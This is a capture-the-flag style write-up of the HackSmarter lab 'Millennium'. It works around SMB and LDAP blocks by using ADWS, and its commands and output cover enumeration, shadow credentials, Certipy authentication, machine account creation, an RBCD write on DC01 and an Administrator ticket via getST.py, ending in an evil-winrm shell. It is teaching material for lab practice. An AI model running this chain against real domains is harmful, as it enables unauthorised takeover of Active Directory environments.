---
title: "HackSmarter: Millennium"
description: Full writeup for Millennium on HackSmarter
date: 2026-11-13
tags:
  - hacksmarter
  - AD
image: /assets/img/posts/millennium/cover.png
difficulty: Medium
categories:
  - Writeups
  - HackSmarter
  - AD Exploitation
author: tr3m0x
permalink: /blog/writeups/hsm/millennium/
published: true
---

## Objective

Millennium Corp recently underwent a penetration test that revealed significant exposure through SMB and LDAP based attack paths. In response, the organization rapidly implemented host-based firewall restrictions and hardened traditional network services across the environment.

Believing these mitigations to be sufficient, Millennium Corp has commissioned a follow-up internal black box penetration assessment from the HackSmarter team under an assumed breach scenario.

As the operator, you are placed inside the corporate network. Traditional lateral movement paths such as SMB and LDAP are heavily restricted or monitored, forcing you to heavily rethink conventional Active Directory enumeration and attack strategies.

Your objective is to:

- Enumerate the environment under constrained network conditions
- Identify alternative attack surfaces beyond SMB and LDAP
- Escalate privileges to achieve full domain compromise and prove post compromise.
- Millennium Corp believes their defenses have closed the gaps exposed in their previous assessment.

Your task is to prove otherwise.

### Initial Access

```text
Username: tester
Password: REDACTED
```

## Reconnaissance

### Port Scanning

I started with a full TCP port scan. The main constraint was already stated in the objective: the firewall blocks the standard LDAP and SMB ports, preventing enumeration through those protocols.

The RustScan results confirmed that several domain-controller services remained reachable, while the usual SMB and LDAP endpoints were unavailable. Notably, ADWS on TCP/9389 was accessible.
```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ sudo rustscan -b 500 -a 10.1.146.212
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Real hackers hack time ⌛

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] File limit higher than batch size. Can increase speed by increasing batch size '-b 924'.
Open 10.1.146.212:88
Open 10.1.146.212:139
Open 10.1.146.212:135
Open 10.1.146.212:464
Open 10.1.146.212:53
Open 10.1.146.212:593
Open 10.1.146.212:3268
Open 10.1.146.212:3269
Open 10.1.146.212:5985
Open 10.1.146.212:9389
Open 10.1.146.212:49189
Open 10.1.146.212:49202
Open 10.1.146.212:49216
Open 10.1.146.212:49232
Open 10.1.146.212:49255
[~] Starting Script(s)
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 19:34 +0000
Initiating Ping Scan at 19:34
Scanning 10.1.146.212 [4 ports]
Completed Ping Scan at 19:34, 0.14s elapsed (1 total hosts)
mass_dns: Using DNS server 127.0.0.53
Initiating Parallel DNS resolution of 1 host. at 19:34
Completed Parallel DNS resolution of 1 host. at 19:34, 0.00s elapsed
Initiating SYN Stealth Scan at 19:34
Scanning millennium.corp (10.1.146.212) [15 ports]
Discovered open port 135/tcp on 10.1.146.212
Discovered open port 53/tcp on 10.1.146.212
Discovered open port 139/tcp on 10.1.146.212
Discovered open port 49202/tcp on 10.1.146.212
Discovered open port 3269/tcp on 10.1.146.212
Discovered open port 49189/tcp on 10.1.146.212
Discovered open port 9389/tcp on 10.1.146.212
Discovered open port 5985/tcp on 10.1.146.212
Discovered open port 464/tcp on 10.1.146.212
Discovered open port 593/tcp on 10.1.146.212
Discovered open port 3268/tcp on 10.1.146.212
Discovered open port 49255/tcp on 10.1.146.212
Discovered open port 49216/tcp on 10.1.146.212
Discovered open port 49232/tcp on 10.1.146.212
Discovered open port 88/tcp on 10.1.146.212
Completed SYN Stealth Scan at 19:34, 3.06s elapsed (15 total ports)
Nmap scan report for millennium.corp (10.1.146.212)
Host is up, received echo-reply ttl 126 (0.50s latency).
Scanned at 2026-12-05 19:34:15 UTC for 3s

PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
88/tcp    open  kerberos-sec     syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
5985/tcp  open  wsman            syn-ack ttl 126
9389/tcp  open  adws             syn-ack ttl 126
49189/tcp open  unknown          syn-ack ttl 126
49202/tcp open  unknown          syn-ack ttl 126
49216/tcp open  unknown          syn-ack ttl 126
49232/tcp open  unknown          syn-ack ttl 126
49255/tcp open  unknown          syn-ack ttl 126

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 3.27 seconds
           Raw packets sent: 20 (856B) | Rcvd: 17 (732B)
```

## Domain Enumeration

### Active Directory Web Services (ADWS)

One important service provides an alternative to conventional LDAP enumeration: Active Directory Web Services (ADWS), listening on TCP/9389.

### About ADWS 

>Port 9389 is the default port for Active Directory Web Services (ADWS), a SOAP-based web service that Microsoft ships on every domain controller. Introduced with Windows Server 2008 R2 and enabled automatically when a server is promoted to a DC, ADWS gives management tools a web-friendly way into the directory: the ActiveDirectory PowerShell module (Get-ADUser, Get-ADComputer, and friends) and the Active Directory Administrative Center (ADAC) both talk to 9389 rather than hitting LDAP directly. Under the hood, ADWS wraps directory queries in SOAP messages over a .NET Net.TCP binding, hands them to the directory service running on the same box, and returns the results. In practice that makes port 9389 an alternate query channel for the same data you’d normally pull over LDAP on port 389 — and, increasingly, the channel attackers reach for precisely because defenders are watching LDAP and not ADWS.

ADWS exposes directory-management functionality through SOAP messages over a .NET Net.TCP binding. This gives us another channel for querying Active Directory when direct LDAP access is restricted. Community tools can use this interface for directory enumeration and, in some cases, object modifications.

[SOAPy](https://github.com/logangoins/SOAPy) is one such tool. It supports reading and writing directory objects through ADWS. Additional ADWS enumeration techniques and tooling are documented in the [HackTricks ADWS enumeration guide](https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/adws-enumeration.html).

With the supplied credentials and ADWS reachable, I proceeded with user enumeration.

### User Enumeration with SOAPy

users enum
```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ SOAPy millennium.corp/tester:'Pencil Testers'@10.1.146.212 --users

  ____   ___    _    ____
 / ___| / _ \  / \  |  _ \ _   _
 \___ \| | | |/ _ \ | |_) | | | |
  ___) | |_| / ___ \|  __/| |_| |
 |____/ \___/_/   \_\_|    \__, |
                           |___/
v1.0.0-dev
@_logangoins
github.com/jlevere

[*] Connecting to 10.1.146.212 for resource:Enumeration
[*] Using query: (&(objectClass=user)(objectCategory=person))
[*] Using distingushedName: DC=millennium,DC=corp
[*] Collecting ADWS data into .soapy_data; use --show to print BOFHound-compatible output
[*] Collecting ADWS data: 6 unique objects saved (+6 new this page; 6 received across 1 pages)
[*] Base ADWS collection complete: 6 objects; collecting ranged attribute values
[+] ADWS data collection complete: 6 objects saved to .soapy_data; run SOAPy --show
```

SOAPy first stores the collected objects in its local data directory. The `--show` option displays the collected information; filtering for `sAMAccountName` gives us the account names.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ SOAPy millennium.corp/tester:'Pencil Testers'@10.1.146.212 --users --show | grep sAMAccountName
sAMAccountName: Administrator
sAMAccountName: Guest
sAMAccountName: krbtgt
sAMAccountName: tester
sAMAccountName: ATHENA
sAMAccountName: Sully
```

SOAPy also provides options for checking common Active Directory configurations and attack paths:

```text
--constrained         Enumerate objects with msds-allowedtodelegateto
--unconstrained       Enumerate objects with TRUSTED_FOR_DELEGATION
--spns                Enumerate accounts with servicePrincipalName set
--asreproastable      Enumerate accounts with DONT_REQ_PREAUTH set
--rbcds               Enumerate accounts with msDs-AllowedToActOnBehalfOfOtherIdentity set
```

The AS-REP roasting and Kerberoasting checks did not identify any candidate accounts. I then moved on to collecting BloodHound data using [SOAPHound](https://github.com/j4s0nmo0n/Soaphound.py), which supports ADWS-based collection.

### BloodHound Collection over ADWS

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ soaphound -u tester -p 'Pencil Testers' -d millennium.corp -dc dc01 -c Stealth --zip

[!] Stealth mode: ADWS only (TCP:9389). The following WILL NOT be collected:
      - GPO settings (GptTmpl.inf, Groups.xml) from SYSVOL
      - User rights assignments (SeDebug, SeImpersonate, SeAssignPrimaryToken, ...)
      - Local administrators derived from GPO RestrictedGroups
      - GPP cpassword credentials
      - Computer session enumeration (SMB/RPC on each host)
    Re-run with '-c Default' for complete coverage.

Namespace(collectionmethod='Stealth', domain='millennium.corp', v=False, ts=False, username='tester', password='REDACTED', hashes=None, kerberos=False, aes_key=None, kdc_ip=None, domain_controller='dc01', zip=True, outputprefix=None, worker_num=100, output_dir='.', cert_find=False, trust_audit=False, cert_find_force_epa='auto', cert_find_skip_web_probe=False, cert_find_skip_ca_rpc=False, cert_find_ca_rpc=False, adcap_get_forest=False, adcap_translate=None, adcap_change_feature=None, adcap_change_feature_dn=None, list_policies_ws=False, enroll_ws=False, cep_url=None, ces_url=None, wstep_ca=None, wstep_template=None, wstep_upn=None, wstep_out=None, insecure_ssl=False, user_agent=None, auth_dc=None)

     .oooooo..o                                oooo                                                .o8
    d8P'    `Y8                                `888                                               "888
    Y88bo.       .ooooo.   .oooo.   oo.ooooo.   888 .oo.    .ooooo.  oooo  oooo  ooo. .oo.    .oooo888      oo.ooooo.  oooo    ooo
     `"Y8888o.  d88' `88b `P  )88b   888' `88b  888P"Y88b  d88' `88b `888  `888  `888P"Y88b  d88' `888       888' `88b  `88.  .8'
         `"Y88b 888   888  .oP"888   888   888  888   888  888   888  888   888   888   888  888   888       888   888   `88..8'
    oo     .d8P 888   888 d8(  888   888   888  888   888  888   888  888   888   888   888  888   888  .o.  888   888    `888'
    8""88888P'  `Y8bod8P' `Y888""8o  888bod8P' o888o o888o `Y8bod8P'  `V88V"V8P' o888o o888o `Y8bod88P" Y8P  888bod8P'     .8'
                                     888                                                                     888       .o..P'
                                    o888o                                                                   o888o      `Y8P'
                                                                                                        (made by @belettet1m0ree)

[INFO] Initiating SOAPHound cache generation to ./Cache.json...
[INFO] Cache.json saved to ./Cache.json
[INFO] Start collecting ...
[INFO] Domains collected : 1
[INFO] Containers collected : 19
[INFO] GPOs collected : 2
[WARNING] Query '(objectClass=msWMI-Som)' returned 0 objects
[INFO] WMI filters collected : 0
[WARNING] Query '(objectClass=trustedDomain)' returned 0 objects
[INFO] Trusts collected: 0
Number of trusts collected: 0
[INFO] [!] Stealth mode: skipping SYSVOL collection (TCP:445). GPO settings, local admins and GPP cpassword will not be in the output.
[INFO] SYSVOL unreachable — GPOChanges will be empty
[INFO] OUs collected : 4
[INFO] Groups collected : 48
[INFO] Users collected : 6
[INFO] Computers collected : 1
Zip file created at : 20261205204958_bloodhound.zip
[+] Collection completed in 40.4s
```

The resulting data can be imported into BloodHound for analysis.

### ACL Analysis and Attack Path


![bh_1](/assets/img/posts/millennium/dh1.png)

The graph reveals a path to Domain Admin through the `Sully` account. The current user has `GenericAll` over `Sully`, and `Sully` has `GenericWrite` over the `DC01` computer object. This provides an opportunity to configure Resource-Based Constrained Delegation (RBCD).

### Attempted Password Reset

I first attempted to change Sully's password using [sopa](https://github.com/Macmod/sopa), but the operation was rejected by Active Directory.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ sopa -u tester -p 'REDACTED' -d millennium.corp --dc 10.0.21.172 set-password --dn 'CN=SULLY,OU=ITOPS,OU=DEPARTMENTS,DC=MILLENNIUM,DC=CORP' --new 'REDACTED'
SOAP Fault [a:SetPasswordFault]: Active Directory returned an error processing the operation. (EDirectoryOperation; The server cannot handle directory requests.; ErrorCode=53; Win32=8245; 0000052D: SvcErr: DSID-031A126C, problem 5003 (WILL_NOT_PERFORM), data 0)
```

The password change was unsuccessful over ADWS, so I switched to a Shadow Credentials attack using SOAPy.

### Shadow Credentials against Sully

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ SOAPy millennium.corp/tester:'Pencil Testers'@10.0.21.172 --shadow-creds add --shadow-target sully

  ____   ___    _    ____
 / ___| / _ \  / \  |  _ \ _   _
 \___ \| | | |/ _ \ | |_) | | | |
  ___) | |_| / ___ \|  __/| |_| |
 |____/ \___/_/   \_\_|    \__, |
                           |___/
v1.0.0-dev
@_logangoins
github.com/jlevere

[*] Searching for target account: sully
[*] Connecting to 10.0.21.172 for resource:Enumeration
[+] Target found: CN=Sully,OU=ITOps,OU=Departments,DC=MILLENNIUM,DC=CORP
[*] Generating certificate...
[+] Certificate generated
[*] Generating KeyCredential...
[+] KeyCredential generated with DeviceID: f18fe6ca-7f8d-243d-4e34-4a742a26897b
[*] Connecting to 10.0.21.172 for resource:Enumeration
[*] Updating msDS-KeyCredentialLink attribute...
[*] Connecting to 10.0.21.172 for resource:Resource
[+] Successfully updated msDS-KeyCredentialLink
[*] No filename provided, using: 3QcsavT4
[*] No password provided, using: REDACTED
/home/tr3m0x/.local/share/pipx/venvs/soapy/lib/python3.14/site-packages/src/shadow_credentials.py:145: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  cert_obj = x509.load_pem_x509_certificate(pem_cert_data, default_backend())
[+] Saved PFX certificate: 3QcsavT4.pfx
[+] PFX password: MUkj2toRtrZzPFbb67gh
```

The certificate and PFX were created successfully, and Certipy was then able to use the PFX to authenticate as Sully and request a TGT. It also retrieved the account's NT hash.

### Configure RBCD

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ certipy auth -pfx 3QcsavT4.pfx -password 'MUkj2toRtrZzPFbb67gh' -dc-ip 10.0.21.172 -domain millennium.corp -username sully
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     No identities found in this certificate
[!] Could not find identity in the provided certificate
[*] Using principal: 'sully@millennium.corp'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'sully.ccache'
[*] Wrote credential cache to 'sully.ccache'
[*] Trying to retrieve NT hash for 'sully'
[*] Got hash for 'sully@millennium.corp': [REDACTED]:[REDACTED]
```


To exploit the delegation path, I created a computer account under my control.
```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ SOAPy millennium.corp/sully:@10.0.21.172 -nt 'REDACTED' --addcomputer comp --computer-pass Password123

  ____   ___    _    ____
 / ___| / _ \  / \  |  _ \ _   _
 \___ \| | | |/ _ \ | |_) | | | |
  ___) | |_| / ___ \|  __/| |_| |
 |____/ \___/_/   \_\_|    \__, |
                           |___/
v1.0.0-dev
@_logangoins
github.com/jlevere

[+] Using machine name: comp
[*] Creating computer account comp$ in CN=Computers,DC=millennium,DC=corp via ADWS ResourceFactory
[+] Using computer password: REDACTED
[*] Connecting to 10.0.21.172 for resource:Enumeration
[*] Connecting to 10.0.21.172 for resource:ResourceFactory
[*] AddRequest successful. Locating newly created object...
[*] Connecting to 10.0.21.172 for resource:Enumeration
[*] Created object DN: CN=comp,CN=Computers,DC=MILLENNIUM,DC=CORP
[+] Computer comp$ successfully created in CN=comp,CN=Computers,DC=MILLENNIUM,DC=CORP
```

Next, I configured the `DC01` computer object to allow the newly created `comp$` account to act on its behalf.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ SOAPy millennium.corp/sully:@10.0.21.172 -nt 'REDACTED' --rbcd add --rbcd-source 'comp$' --rbcd-target 'DC01$'

  ____   ___    _    ____
 / ___| / _ \  / \  |  _ \ _   _
 \___ \| | | |/ _ \ | |_) | | | |
  ___) | |_| / ___ \|  __/| |_| |
 |____/ \___/_/   \_\_|    \__, |
                           |___/
v1.0.0-dev
@_logangoins
github.com/jlevere

[*] Connecting to 10.0.21.172 for resource:Enumeration
[*] Connecting to 10.0.21.172 for resource:Resource
[+] msDS-AllowedToActOnBehalfOfIdentity written successfully!
[+] comp$ can delegate to DC01$
```

With the RBCD relationship in place, I requested a service ticket while impersonating the Administrator account. Since WinRM uses HTTP, I requested a ticket for the `HTTP/DC01.MILLENNIUM.CORP` SPN.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ getST.py -spn 'HTTP/DC01.MILLENNIUM.CORP' -impersonate 'Administrator' 'millennium.corp/comp$:Password123'

Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache
```

### Domain Administrator Access over WinRM

Using the Kerberos ticket, I connected to the domain controller through WinRM.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Millennium]
└─$ evil-winrm -i DC01.MILLENNIUM.CORP -r MILLENNIUM.CORP

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```




## Conclusion

This assessment demonstrates that restricting SMB and LDAP does not eliminate Active Directory attack paths. ADWS remained available and enabled directory enumeration, BloodHound collection, Shadow Credentials, and the configuration of an RBCD path that ultimately provided Domain Administrator access.